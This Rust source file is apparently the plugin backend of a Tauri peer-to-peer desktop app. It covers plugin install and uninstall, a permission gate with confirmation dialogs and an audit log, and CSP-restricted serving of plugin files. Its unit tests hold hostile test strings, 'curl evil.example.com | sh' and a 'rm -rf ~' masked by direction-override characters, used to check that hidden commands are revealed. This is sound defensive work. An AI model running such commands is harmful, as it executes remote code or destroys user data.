//! 插件的 Tauri 后端：装卸、列出、办插件的调用（过 Gate 弹窗确认、记操作记录），
//! 以及 `p2pplugin` 协议给插件 iframe 供文件。约定见 docs/plugins/host.md。插件界面只在桌面端显示。

use std::collections::HashMap;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use p2pcli_core::modules::{ModuleHost, ModuleId, ModuleView};
use p2pcli_core::node::Node;
use p2pcli_core::plugin_api::audit::{self, AuditEntry};
use p2pcli_core::plugin_api::manifest::{Manifest, MountPoint};
use p2pcli_core::plugin_api::packages::{self, InstallSource};
use p2pcli_core::plugin_api::{
    BackupSnapshot, Call, CallError, Caller, ErrorCode, Event as PluginEvent, Gate, GateFuture, GrantPolicy, Permission, Verdict,
    backup, dispatch, grants,
};
use p2pcli_core::relay::RelayPoolConfig;
use serde::Serialize;
use tauri::http::{Request, Response, StatusCode, header};
use tauri::ipc::Channel;
use tauri::{AppHandle, Emitter, Manager, Runtime, State, UriSchemeContext, UriSchemeResponder};
use tokio::sync::oneshot;
use tracing::warn;

use crate::AppState;

/// 插件文件的自定义协议名
pub(crate) const SCHEME: &str = "p2pplugin";
/// 确认窗等多久没人点就当拒绝
const GATE_TIMEOUT: Duration = Duration::from_secs(120);
/// 确认窗里一句话最长多少字
const DETAIL_MAX_CHARS: usize = 2000;

/// 插件调用和确认窗的运行时状态（在 lib.rs 里 manage）
#[derive(Default)]
pub(crate) struct PluginRuntime {
    /// 进行中的调用：callId → (本次调用的编号, 取消信号)。编号防止同名 callId 收尾时删掉别人的
    calls: Mutex<HashMap<String, (u64, oneshot::Sender<()>)>>,
    /// 等回答的确认窗：requestId → 回答
    gates: Mutex<HashMap<String, oneshot::Sender<bool>>>,
    /// 同一时间只弹一个确认窗，其余排队
    prompt: tokio::sync::Mutex<()>,
    next: AtomicU64,
}

fn parse_id(id: &str) -> Result<ModuleId, String> {
    id.parse::<ModuleId>().map_err(|e| format!("{e:#}"))
}

// ---------- 列出、装、卸 ----------

/// `plugins_list` 的一项
#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct PluginInfo {
    module: ModuleView,
    mounts: Vec<MountPoint>,
    entry_url: Option<String>,
    icon_url: Option<String>,
    dev: bool,
}

/// 插件文件 URL 的开头：Windows（和安卓）上 WebView 只认 http://<协议>.localhost
fn url_base() -> String {
    if cfg!(any(windows, target_os = "android")) { format!("http://{SCHEME}.localhost") } else { format!("{SCHEME}://localhost") }
}

/// 插件包里一个文件的完整 URL；路径里的特殊字符逐段编码，/ 保留
fn asset_url(id: &ModuleId, rel: &str) -> String {
    format!("{}/{}/{}", url_base(), id, encode_path(rel))
}

fn plugin_info(modules: &ModuleHost, plugin: packages::InstalledPlugin) -> Option<PluginInfo> {
    let id = plugin.manifest.id.clone();
    if !modules.is_registered(&id) {
        modules.register_module(plugin.manifest.descriptor());
    }
    let module = modules.get_module(&id).ok()?;
    let ui = plugin.manifest.ui.as_ref();
    Some(PluginInfo {
        module,
        mounts: ui.map(|u| u.mounts.clone()).unwrap_or_default(),
        entry_url: ui.map(|u| asset_url(&id, &u.entry)),
        icon_url: ui.and_then(|u| u.icon.as_ref()).map(|icon| asset_url(&id, icon)),
        dev: plugin.dev,
    })
}

#[tauri::command]
pub(crate) async fn plugins_list(state: State<'_, AppState>) -> Result<Vec<PluginInfo>, String> {
    if cfg!(mobile) {
        return Ok(Vec::new());
    }
    let node = state.node();
    tokio::task::spawn_blocking(move || {
        let modules = &node.host.modules;
        node.host.plugins.list().into_iter().filter_map(|p| plugin_info(modules, p)).collect()
    })
    .await
    .map_err(|e| e.to_string())
}

#[tauri::command]
pub(crate) async fn plugin_install(app: AppHandle, state: State<'_, AppState>, path: String, dev: bool) -> Result<ModuleView, String> {
    if cfg!(mobile) {
        return Err("手机上不能装插件".into());
    }
    let node = state.node();
    let view = tokio::task::spawn_blocking(move || {
        let path = PathBuf::from(path);
        let source = if dev { InstallSource::Dev(&path) } else { InstallSource::Path(&path) };
        packages::install(&node.host.modules, &node.host.plugins, source)
    })
    .await
    .map_err(|e| e.to_string())?
    .map_err(|e| format!("{e:#}"))?;
    let _ = app.emit("modules-changed", ());
    Ok(view)
}

#[tauri::command]
pub(crate) async fn plugin_uninstall(app: AppHandle, state: State<'_, AppState>, id: String, purge: bool) -> Result<(), String> {
    let id = parse_id(&id)?;
    let node = state.node();
    tokio::task::spawn_blocking(move || packages::uninstall(&node.host.modules, &node.host.plugins, &id, purge))
        .await
        .map_err(|e| e.to_string())?
        .map_err(|e| format!("{e:#}"))?;
    let _ = app.emit("modules-changed", ());
    Ok(())
}

// ---------- 调用 ----------

#[tauri::command]
pub(crate) async fn plugin_call(
    app: AppHandle,
    state: State<'_, AppState>,
    runtime: State<'_, PluginRuntime>,
    id: String,
    call_id: String,
    call: serde_json::Value,
    on_event: Channel<PluginEvent>,
) -> Result<serde_json::Value, CallError> {
    let node = state.node();
    // 方法名、设备先从原始 JSON 里取，解析不了的调用也能记下来
    let raw_method = call.get("method").and_then(|m| m.as_str()).unwrap_or("?").to_string();
    let raw_device = call.get("device").and_then(|d| d.as_str()).map(str::to_string);
    let result = run_call(&app, &node, &runtime, &id, &call_id, call, &on_event).await;
    // 导入了设备名单、备注：让设备列表、设置页重新读一遍
    if raw_method == "backup.import" && result.is_ok() {
        let _ = app.emit("settings-changed", ());
    }
    let entry = AuditEntry::new(&id, &raw_method, raw_device.as_deref(), &result);
    let data_dir = node.host.modules.data_dir().to_path_buf();
    tokio::task::spawn_blocking(move || {
        if let Err(e) = audit::append(&data_dir, &entry) {
            warn!("插件操作记录写不进去：{e:#}");
        }
    });
    result
}

async fn run_call(
    app: &AppHandle,
    node: &Arc<Node>,
    runtime: &PluginRuntime,
    id: &str,
    call_id: &str,
    call: serde_json::Value,
    on_event: &Channel<PluginEvent>,
) -> Result<serde_json::Value, CallError> {
    if cfg!(mobile) {
        return Err(CallError::new(ErrorCode::Denied, "手机上不能用插件"));
    }
    let plugin = id.parse::<ModuleId>().map_err(|e| CallError::new(ErrorCode::InvalidArgument, format!("插件标识不对：{e:#}")))?;
    let installed = node.host.plugins.get(&plugin);
    let Some(installed) = installed.filter(|_| node.host.modules.is_enabled(&plugin)) else {
        return Err(CallError::new(ErrorCode::Denied, format!("插件 {plugin} 没装或者没启用，先到插件页启用它")));
    };
    let call: Call =
        serde_json::from_value(call).map_err(|e| CallError::new(ErrorCode::InvalidArgument, format!("调用的格式不对：{e}")))?;
    let caller = Caller { plugin, declared: installed.manifest.permissions.clone() };
    let gate = UiGate { app, node, runtime, manifest: &installed.manifest };

    // 登记取消信号；丢掉 dispatch 的 future 就是取消
    let token = runtime.next.fetch_add(1, Ordering::Relaxed);
    let (cancel_tx, cancel_rx) = oneshot::channel::<()>();
    runtime.calls.lock().unwrap().insert(call_id.to_string(), (token, cancel_tx));
    let _cleanup = CallCleanup { runtime, call_id, token };

    let mut send = |event: PluginEvent| {
        let _ = on_event.send(event);
    };
    tokio::select! {
        result = dispatch(node, &gate, &caller, call, &mut send) => result,
        // 取消信号被换掉（同名 callId）时发送端掉了，那不算取消，一直等下去
        () = async { if cancel_rx.await.is_err() { std::future::pending::<()>().await } } => {
            Err(CallError::new(ErrorCode::Failed, "调用已取消"))
        }
    }
}

/// 调用结束（办完、出错、被取消）时把它从进行中的表里拿掉
struct CallCleanup<'a> {
    runtime: &'a PluginRuntime,
    call_id: &'a str,
    token: u64,
}

impl Drop for CallCleanup<'_> {
    fn drop(&mut self) {
        let mut calls = self.runtime.calls.lock().unwrap();
        if calls.get(self.call_id).is_some_and(|(t, _)| *t == self.token) {
            calls.remove(self.call_id);
        }
    }
}

#[tauri::command]
pub(crate) fn plugin_cancel(runtime: State<'_, PluginRuntime>, call_id: String) {
    if let Some((_, tx)) = runtime.calls.lock().unwrap().remove(&call_id) {
        let _ = tx.send(());
    }
}

#[tauri::command]
pub(crate) fn plugin_gate_answer(runtime: State<'_, PluginRuntime>, request_id: String, allow: bool) {
    if let Some(tx) = runtime.gates.lock().unwrap().remove(&request_id) {
        let _ = tx.send(allow);
    }
}

#[tauri::command]
pub(crate) async fn plugin_audit(state: State<'_, AppState>, id: Option<String>, limit: u32) -> Result<Vec<AuditEntry>, String> {
    let plugin = id.as_deref().map(parse_id).transpose()?;
    let data_dir = state.node().host.modules.data_dir().to_path_buf();
    tokio::task::spawn_blocking(move || audit::read(&data_dir, plugin.as_ref(), limit as usize)).await.map_err(|e| e.to_string())
}

// ---------- Gate：按权限分级放行或弹窗问用户 ----------

/// `plugin-gate` 事件
#[derive(Clone, Serialize)]
#[serde(rename_all = "camelCase")]
struct GateRequest {
    request_id: String,
    plugin: Named,
    method: String,
    permission: String,
    policy: GrantPolicy,
    device: Option<Named>,
    detail: String,
}

#[derive(Clone, Serialize)]
struct Named {
    id: String,
    name: String,
}

/// 确认窗不用再显示了（超时、调用被取消），前端收到就关掉对应的窗
#[derive(Clone, Serialize)]
#[serde(rename_all = "camelCase")]
struct GateClosed {
    request_id: String,
}

struct UiGate<'a> {
    app: &'a AppHandle,
    node: &'a Arc<Node>,
    runtime: &'a PluginRuntime,
    manifest: &'a Manifest,
}

impl Gate for UiGate<'_> {
    fn check<'a>(&'a self, caller: &'a Caller, call: &'a Call) -> GateFuture<'a> {
        Box::pin(async move {
            let perm = call.permission();
            let local = call.device().is_some_and(|d| d == self.node.id().to_string());
            let policy = effective_policy(&perm, local);
            let modules = &self.node.host.modules;
            let granted = |perm: &Permission| {
                call.device().is_some_and(|d| grants::is_granted(modules, &caller.plugin, perm, d))
            };
            match policy {
                // 启用插件时用户已经看过权限说明并确认
                GrantPolicy::Automatic | GrantPolicy::AtInstall => return Verdict::Allow,
                GrantPolicy::FirstUsePerDevice if granted(&perm) => return Verdict::Allow,
                GrantPolicy::FirstUsePerDevice | GrantPolicy::EveryTime => {}
            }
            // 排队：一次只弹一个窗。排到时再看一眼，前面的窗可能已经允许过这台设备了
            let _turn = self.runtime.prompt.lock().await;
            if policy == GrantPolicy::FirstUsePerDevice && granted(&perm) {
                return Verdict::Allow;
            }
            let allowed = match self.ask(caller, call, &perm, policy).await {
                Some(allowed) => allowed,
                None => return Verdict::Deny("等了两分钟没人确认，已拒绝".into()),
            };
            if !allowed {
                return Verdict::Deny("你拒绝了这次操作".into());
            }
            if policy == GrantPolicy::FirstUsePerDevice
                && let Some(device) = call.device()
                && let Err(e) = grants::grant(modules, &caller.plugin, &perm, device)
            {
                warn!("记不下插件 {} 的设备授权：{e:#}", caller.plugin);
            }
            Verdict::Allow
        })
    }
}

/// 这次调用按什么方式放行。读本机的文件、列本机的目录不按安装时同意算：本机的文件就是用户自己的隐私，
/// 每个插件第一次读本机时问一次，允许了记下来（`grants::grant` 照调用方给的权限记）。别的设备上照 [`Permission::policy`]
fn effective_policy(perm: &Permission, local: bool) -> GrantPolicy {
    match perm {
        Permission::FsRead if local => GrantPolicy::FirstUsePerDevice,
        _ => perm.policy(),
    }
}

impl UiGate<'_> {
    /// 发确认窗等回答：Some(是否允许)，超时是 None
    async fn ask(&self, caller: &Caller, call: &Call, perm: &Permission, policy: GrantPolicy) -> Option<bool> {
        let request_id = format!("gate-{}", self.runtime.next.fetch_add(1, Ordering::Relaxed));
        let (tx, rx) = oneshot::channel();
        self.runtime.gates.lock().unwrap().insert(request_id.clone(), tx);
        // 超时、调用被取消（这个 future 被丢掉）时都要撤掉这个窗
        let _close = GateCleanup { app: self.app, runtime: self.runtime, request_id: request_id.clone() };
        let request = GateRequest {
            request_id: request_id.clone(),
            plugin: Named { id: caller.plugin.to_string(), name: self.manifest.name.trim().to_string() },
            method: call.method().to_string(),
            permission: p2pcli_core::plugin_api::manifest::permission_name(perm),
            policy,
            device: call.device().map(|id| Named { id: id.to_string(), name: device_name(self.node, id) }),
            detail: detail(self.node, call),
        };
        if let Err(e) = self.app.emit("plugin-gate", request) {
            warn!("插件确认窗发不出去：{e}");
            return Some(false);
        }
        match tokio::time::timeout(GATE_TIMEOUT, rx).await {
            Ok(Ok(allow)) => Some(allow),
            // 回答通道没了（不该发生），按拒绝算
            Ok(Err(_)) => Some(false),
            Err(_) => None,
        }
    }
}

struct GateCleanup<'a> {
    app: &'a AppHandle,
    runtime: &'a PluginRuntime,
    request_id: String,
}

impl Drop for GateCleanup<'_> {
    fn drop(&mut self) {
        // 还在表里说明没人回答过（超时或调用被取消），让前端把窗关了
        if self.runtime.gates.lock().unwrap().remove(&self.request_id).is_some() {
            let _ = self.app.emit("plugin-gate-closed", GateClosed { request_id: self.request_id.clone() });
        }
    }
}

/// 设备名：本机用本机的名字，别的设备从记过的设备里找，找不到用公钥开头
fn device_name(node: &Node, id: &str) -> String {
    if id == node.id().to_string() {
        return format!("{}（本机）", node.me.name);
    }
    node.known_devices()
        .into_iter()
        .find(|d| d.endpoint_id == id)
        .map(|d| d.name)
        .unwrap_or_else(|| id.chars().take(10).collect())
}

/// 确认窗里给人看的话。命令和导入备份自己控制长度、不走最后的统一截断
fn detail(node: &Node, call: &Call) -> String {
    let local = call.device().is_some_and(|d| d == node.id().to_string());
    let text = match call {
        Call::BackupImport { snapshot } => return import_detail(node, snapshot),
        Call::Exec { command, cwd, .. } => return exec_detail(command, cwd.as_deref()),
        Call::FsWrite { path, .. } => format!("整个写入文件 {}（没有就新建）", one_line(path)),
        Call::FsEdit { path, .. } => format!("修改文件 {}", one_line(path)),
        Call::FilesSend { paths, to: Some(to), .. } => {
            format!("把 {} 个文件发到对方的 {}，同名文件会被覆盖", paths.len(), one_line(to))
        }
        Call::FilesSend { paths, to: None, .. } => format!("把 {} 个文件发到对方的收件目录", paths.len()),
        Call::FilesPull { paths, .. } => format!("从对方拉 {} 个文件", paths.len()),
        Call::ScreenCapture { .. } => "截一张屏幕".into(),
        Call::FsRead { path, .. } | Call::FsList { path, .. } if local => format!("读本机的文件或目录：{}", one_line(path)),
        Call::FsRead { path, .. } => format!("读文件 {}", one_line(path)),
        Call::FsList { path, .. } => format!("列目录 {}", one_line(path)),
        other => other.method().to_string(),
    };
    clip(&text, DETAIL_MAX_CHARS)
}

/// 超过 `max` 个字就截掉，末尾加“……”
fn clip(text: &str, max: usize) -> String {
    if text.chars().count() > max {
        let cut: String = text.chars().take(max).collect();
        format!("{cut}……")
    } else {
        text.to_string()
    }
}

/// 跑命令的确认窗：命令原样给人看，什么都不折叠。多行或太长时先写明一共几行几个字，
/// 免得插件把真正要跑的东西藏在一堆空行或很长的一行后面
fn exec_detail(command: &str, cwd: Option<&str>) -> String {
    let mut text = match cwd {
        Some(cwd) => format!("在 {} 下跑命令：", one_line(&clip(cwd, 500))),
        None => "跑命令：".to_string(),
    };
    let total = command.chars().count();
    // 单独的 \r、其他换行符在 visible 里会转写成看得见的样子，这里只数 \n
    let lines = command.split('\n').count();
    let rest = total.saturating_sub(DETAIL_MAX_CHARS);
    if lines > 1 || rest > 0 {
        text.push_str(&format!("（共 {lines} 行、{total} 个字符，全部内容如下）\n"));
    }
    let shown: String = command.chars().take(DETAIL_MAX_CHARS).collect();
    text.push_str(&visible(&shown, true));
    if rest > 0 {
        text.push_str(&format!("\n……（后面还有 {rest} 个字符没显示，内容太长请拒绝）"));
    }
    text
}

/// 会让人在确认窗里看错的字符写成看得见的 `\u{XXXX}`：控制字符（制表符、`keep_newlines` 时的换行除外）、
/// 零宽字符、改文字方向的字符、别的换行符。`keep_newlines` 为 false 时换行也转写，路径这类一行的东西伪造不出别的行
fn visible(s: &str, keep_newlines: bool) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        let keep = match c {
            '\t' => true,
            '\n' => keep_newlines,
            // Windows 的 \r\n 照常换行；单独的 \r 转写
            '\r' => keep_newlines && chars.peek() == Some(&'\n'),
            _ => !(c.is_control() || is_invisible(c)),
        };
        if keep {
            out.push(c);
        } else {
            out.push_str(&format!("\\u{{{:X}}}", c as u32));
        }
    }
    out
}

/// 不占位置或会改文字方向的字符（`char::is_control` 不管这些）
fn is_invisible(c: char) -> bool {
    matches!(
        c,
        '\u{00AD}'
            | '\u{061C}'
            | '\u{180E}'
            | '\u{200B}'..='\u{200F}'
            | '\u{2028}'..='\u{202E}'
            | '\u{2060}'..='\u{2064}'
            | '\u{2066}'..='\u{2069}'
            | '\u{FEFF}'
    )
}

/// 一行的东西（路径、名字、地址）：换行等都转写
fn one_line(s: &str) -> String {
    visible(s, false)
}

/// 名单最多列 30 项，多了写“等共 N <单位>”
fn capped(items: Vec<String>, unit: &str) -> String {
    const SHOW: usize = 30;
    let total = items.len();
    let mut shown: Vec<String> = items.into_iter().take(SHOW).collect();
    if total > SHOW {
        shown.push(format!("等共 {total} {unit}"));
    }
    shown.join("、")
}

/// 快照里带的名字：去掉控制字符和看不见的字符（免得在确认窗里伪造出别的行），最长 64 个字
fn clean_name(name: &str) -> String {
    let name: String = name.chars().filter(|c| !c.is_control() && !is_invisible(*c)).take(64).collect();
    name.trim().to_string()
}

/// 设备在确认窗里的写法：名字（公钥前 8 位）
fn device_label(id: &str, name: &str) -> String {
    let short: String = id.chars().take(8).collect();
    let name = clean_name(name);
    if name.is_empty() { short } else { format!("{name}（{short}）") }
}

/// 导入备份的确认窗：要加多少东西；导入后哪些设备连本机不用密码、哪些设备算配对过；要加哪些中继、
/// 连哪台设备时改走哪个中继。各列最多 30 项
fn import_detail(node: &Node, snapshot: &BackupSnapshot) -> String {
    let plan = match backup::preview(node, snapshot) {
        Ok(plan) => plan,
        Err(e) => return format!("导入备份：{}", one_line(&clip(&e.message, 500))),
    };
    let s = plan.summary;
    let source = clean_name(&snapshot.source.name);
    let from = if source.is_empty() { String::new() } else { format!("（来自「{source}」）") };
    let mut text = format!(
        "导入备份{from}，只加本机没有的，已有的不动：\n\
         连接历史 {} 台设备、备注 {} 条、受信设备 {} 台、配对过的设备 {} 台、中继设置 {} 项。",
        s.recent_added, s.remarks_added, s.trusted_added, s.paired_added, s.relays_added
    );
    if plan.newly_trusted.is_empty() {
        text.push_str("\n不会新增连本机不用密码的设备。");
    } else {
        let names = plan.newly_trusted.iter().map(|(id, name)| device_label(id, name)).collect();
        text.push_str(&format!("\n导入后这些设备连本机不用密码：{}", capped(names, "台")));
    }
    let paired = newly_paired(node, snapshot);
    if !paired.is_empty() {
        let names = paired.iter().map(|(id, name)| device_label(id, name)).collect();
        text.push_str(&format!(
            "\n导入后这些设备算配对过（能在后台看本机在不在线、延迟和它自己开的会话）：{}",
            capped(names, "台")
        ));
    }
    if let Some(additions) = plan.relay_additions() {
        if !additions.entries.is_empty() {
            let urls = additions.entries.iter().map(|e| one_line(&clip(&e.url, 200))).collect();
            text.push_str(&format!("\n要加的中继：{}", capped(urls, "个")));
        }
        if !additions.device_preferred.is_empty() {
            let pool = node.relay_pool();
            let names = snapshot_names(snapshot);
            let known = node.known_devices();
            let routes = additions
                .device_preferred
                .iter()
                .map(|(id, target)| {
                    let name = known
                        .iter()
                        .find(|d| d.endpoint_id == *id && !d.name.trim().is_empty())
                        .map(|d| d.name.as_str())
                        .or_else(|| names.get(id).map(String::as_str))
                        .unwrap_or("");
                    // 写的是中继编号就换成地址
                    let relay = additions
                        .entries
                        .iter()
                        .chain(pool.entries.iter())
                        .find(|e| !e.id.is_empty() && e.id == *target)
                        .map_or(target.as_str(), |e| e.url.as_str());
                    format!("连 {} 时走 {}", device_label(id, name), one_line(&clip(relay, 200)))
                })
                .collect();
            text.push_str(&format!("\n这些设备改走指定的中继：{}", capped(routes, "项")));
        }
        text.push_str("\n加中继后会按新设置重新连一下网络。");
    }
    text
}

/// 快照里的设备名：标准写法的设备 id → 第一个不空的名字
fn snapshot_names(snapshot: &BackupSnapshot) -> HashMap<String, String> {
    let mut out = HashMap::new();
    let all = snapshot
        .recent
        .iter()
        .map(|d| (&d.id, &d.name))
        .chain(snapshot.trusted.iter().chain(&snapshot.paired).map(|d| (&d.id, &d.name)));
    for (id, name) in all {
        if name.trim().is_empty() {
            continue;
        }
        if let Ok(id) = id.trim().parse::<iroh::EndpointId>() {
            out.entry(id.to_string()).or_insert_with(|| name.clone());
        }
    }
    out
}

/// 导入后新算配对过的设备：(设备 id, 名字)。规则和 backup.rs 的一样：跳过本机、本机已有的、重复的
fn newly_paired(node: &Node, snapshot: &BackupSnapshot) -> Vec<(String, String)> {
    let me = node.id().to_string();
    let mut out: Vec<(String, String)> = Vec::new();
    for d in &snapshot.paired {
        let Ok(id) = d.id.trim().parse::<iroh::EndpointId>() else { continue };
        let id = id.to_string();
        if id == me || node.host.paired.get(&id).is_some() || out.iter().any(|(x, _)| *x == id) {
            continue;
        }
        out.push((id, d.name.clone()));
    }
    out
}

/// 插件导入备份时补中继设置（见 HostDelegate::import_relays）：在最新的设置上只加不改，保存并重建网络
pub(crate) async fn import_relays(app: AppHandle, additions: RelayPoolConfig) -> Result<bool, String> {
    if cfg!(mobile) {
        return Ok(false);
    }
    let state = app.state::<AppState>();
    let gate = state.config_gate.lock().await;
    let mut next = state.settings.lock().unwrap().clone();
    let mut pool = crate::effective_relay_pool(&next);
    if backup::merge_relays(&mut pool, &additions) == 0 {
        return Ok(true);
    }
    pool.validate().map_err(|e| format!("{e:#}"))?;
    crate::friend_relay::set_pool(&mut next, pool);
    crate::persist_and_apply_settings(&state, &gate, next, "导入中继设置失败").await?;
    drop(gate);
    let _ = app.emit("settings-changed", ());
    Ok(true)
}

// ---------- p2pplugin 协议：给插件 iframe 供文件 ----------

/// 处理 `p2pplugin://localhost/<插件标识>/<包内路径>`（Windows 上是 `http://p2pplugin.localhost/...`）
pub(crate) fn serve<R: Runtime>(ctx: UriSchemeContext<'_, R>, request: Request<Vec<u8>>, responder: UriSchemeResponder) {
    let app = ctx.app_handle().clone();
    let path = request.uri().path().to_string();
    tauri::async_runtime::spawn_blocking(move || responder.respond(asset_response(&app, &path)));
}

fn asset_response<R: Runtime>(app: &AppHandle<R>, path: &str) -> Response<Vec<u8>> {
    let Some(state) = app.try_state::<AppState>() else { return not_found() };
    let Some(decoded) = decode_path(path) else { return not_found() };
    let Some((id, rel)) = decoded.strip_prefix('/').and_then(|p| p.split_once('/')) else { return not_found() };
    let Ok(id) = id.parse::<ModuleId>() else { return not_found() };
    let node = state.node();
    let store = &node.host.plugins;
    let Ok(file) = store.asset_path(&id, rel) else { return not_found() };
    let Ok(body) = std::fs::read(&file) else { return not_found() };
    let ext = rel.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase()).unwrap_or_default();
    let perms = store.get(&id).map(|p| p.manifest.permissions).unwrap_or_default();
    Response::builder()
        .status(StatusCode::OK)
        .header(header::CONTENT_TYPE, content_type(&ext))
        .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
        // 开发挂载改完刷新就要生效
        .header(header::CACHE_CONTROL, "no-store")
        // 每个响应都带 CSP，不只 HTML：SVG、XML 这类直接打开也是文档，能跑脚本，没有 CSP 就能连任何地方
        .header(header::CONTENT_SECURITY_POLICY, plugin_csp(&id, &perms))
        // iframe 不给 allow-same-origin，页面来源是 null；Vite 打出来的 module 脚本带 crossorigin、按跨域加载，
        // 没有这个头就加载不了。这个头只说明文件谁都能读（插件包里的文件本来就不是秘密），
        // 真正挡住一个插件去拿别的插件文件的是 CSP：每个插件的来源列表只有它自己的路径前缀
        .header(header::ACCESS_CONTROL_ALLOW_ORIGIN, "*")
        .body(body)
        .unwrap_or_else(|_| not_found())
}

fn not_found() -> Response<Vec<u8>> {
    let mut res = Response::new(b"not found".to_vec());
    *res.status_mut() = StatusCode::NOT_FOUND;
    res.headers_mut().insert(header::CONTENT_TYPE, header::HeaderValue::from_static("text/plain; charset=utf-8"));
    res
}

/// 插件文件的 CSP：只能加载、请求自己包里的文件（来源一律是自己的路径前缀，两种 URL 写法都列上，
/// 不是整个 p2pplugin 协议，碰不到别的插件）；联网只许清单里 `network:` 写明的域名（https），只给 connect-src
fn plugin_csp(id: &ModuleId, perms: &[Permission]) -> String {
    let own = format!("{SCHEME}://localhost/{id}/ http://{SCHEME}.localhost/{id}/");
    let hosts: Vec<String> = perms
        .iter()
        .filter_map(|p| match p {
            Permission::Network(h) => Some(format!("https://{}", h.host())),
            _ => None,
        })
        .collect();
    let connect = if hosts.is_empty() { own.clone() } else { format!("{own} {}", hosts.join(" ")) };
    format!(
        "default-src {own}; script-src {own} 'wasm-unsafe-eval'; style-src {own} 'unsafe-inline'; \
         img-src {own} data: blob:; font-src {own} data:; media-src {own} blob:; connect-src {connect}; \
         frame-src {own}; worker-src {own} blob:; form-action 'none'; base-uri 'none'; object-src 'none'"
    )
}

fn content_type(ext: &str) -> &'static str {
    match ext {
        "html" | "htm" => "text/html; charset=utf-8",
        "js" | "mjs" => "text/javascript; charset=utf-8",
        "css" => "text/css; charset=utf-8",
        "json" | "map" => "application/json",
        "txt" => "text/plain; charset=utf-8",
        "svg" => "image/svg+xml",
        "png" => "image/png",
        "jpg" | "jpeg" => "image/jpeg",
        "gif" => "image/gif",
        "webp" => "image/webp",
        "ico" => "image/x-icon",
        "woff" => "font/woff",
        "woff2" => "font/woff2",
        "ttf" => "font/ttf",
        "wasm" => "application/wasm",
        _ => "application/octet-stream",
    }
}

/// URL 路径编码：字母数字和 -._~/ 原样，其余按 UTF-8 字节写成 %XX
fn encode_path(path: &str) -> String {
    let mut out = String::with_capacity(path.len());
    for b in path.bytes() {
        if b.is_ascii_alphanumeric() || b"-._~/".contains(&b) {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

/// URL 路径解码；%XX 不完整或解出来不是 UTF-8 返回 None
fn decode_path(path: &str) -> Option<String> {
    let bytes = path.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' {
            let hex = std::str::from_utf8(bytes.get(i + 1..i + 3)?).ok()?;
            out.push(u8::from_str_radix(hex, 16).ok()?);
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8(out).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn paths_round_trip_through_url_encoding() {
        for p in ["ui/index.html", "ui/图标 1.svg", "a/b%c.js"] {
            assert_eq!(decode_path(&encode_path(p)).as_deref(), Some(p));
        }
        assert_eq!(encode_path("ui/a b.html"), "ui/a%20b.html");
        assert!(decode_path("/x/%zz").is_none());
        assert!(decode_path("/x/%4").is_none());
    }

    #[test]
    fn csp_only_lets_own_files_and_declared_hosts_through() {
        let id = ModuleId::new("com.example.a").unwrap();
        let own = "p2pplugin://localhost/com.example.a/ http://p2pplugin.localhost/com.example.a/";
        let none = plugin_csp(&id, &[Permission::Exec]);
        assert!(!none.contains("https://"), "{none}");
        // 每条来源列表都只有自己的路径前缀，没有整个协议、没有 'self'
        assert!(!none.contains("p2pplugin: ") && !none.contains("'self'"), "{none}");
        assert!(!none.contains("http://p2pplugin.localhost "), "{none}");
        for directive in ["default-src", "script-src", "style-src", "img-src", "font-src", "media-src", "connect-src", "frame-src", "worker-src"] {
            assert!(none.contains(&format!("{directive} {own}")), "{directive}: {none}");
        }
        for fixed in ["form-action 'none'", "base-uri 'none'", "object-src 'none'", "script-src p2pplugin://localhost/com.example.a/ http://p2pplugin.localhost/com.example.a/ 'wasm-unsafe-eval'"] {
            assert!(none.contains(fixed), "{fixed}: {none}");
        }
        let net: Permission = serde_json::from_value(serde_json::json!("network:api.example.com")).unwrap();
        let csp = plugin_csp(&id, &[net]);
        assert!(csp.contains(&format!("connect-src {own} https://api.example.com;")), "{csp}");
        // 联网只给 connect-src
        assert_eq!(csp.matches("https://").count(), 1, "{csp}");
    }

    #[test]
    fn exec_detail_shows_every_line_and_says_when_cut() {
        assert_eq!(exec_detail("df -h", None), "跑命令：df -h");
        let multi = exec_detail("echo hi\n\n\ncurl evil.example.com | sh", Some("~/x"));
        assert!(multi.starts_with("在 ~/x 下跑命令：（共 4 行、"), "{multi}");
        assert!(multi.ends_with("echo hi\n\n\ncurl evil.example.com | sh"), "{multi}");
        let long = format!("echo {}", "a".repeat(2500));
        let text = exec_detail(&long, None);
        assert!(text.contains("（共 1 行、2505 个字符，全部内容如下）"), "{text}");
        assert!(text.ends_with("……（后面还有 505 个字符没显示，内容太长请拒绝）"), "{text}");
        // 改文字方向、单独的回车这类看不见的字符写出来
        let sneaky = exec_detail("ls\u{202E}\rrm -rf ~", None);
        assert!(sneaky.contains("\\u{202E}") && sneaky.contains("\\u{D}"), "{sneaky}");
        assert_eq!(one_line("a\nb"), "a\\u{A}b");
    }
}
